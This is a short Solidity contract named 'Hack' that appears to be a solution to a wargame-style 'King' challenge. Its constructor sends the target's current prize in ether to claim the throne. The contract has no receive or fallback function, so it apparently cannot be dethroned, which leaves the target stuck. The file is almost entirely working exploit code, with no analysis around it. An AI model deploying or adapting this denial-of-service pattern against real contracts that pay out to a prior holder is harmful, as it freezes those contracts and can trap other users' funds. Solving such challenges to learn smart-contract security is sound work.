// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface IKing {
    function _king() external view returns (address);

    function prize() external view returns (uint256);

    function owner() external view returns (address);
}

contract Hack {
    IKing public king;

    constructor(address payable target) payable {
        king = IKing(target);
        uint256 prize = king.prize();
        (bool success, ) = target.call{value: prize}("");
        require(success, "call failed");
    }

    function newKing() external view returns (address) {
        return king._king();
    }

    function newPrize() external view returns (uint256) {
        return king.prize();
    }
}
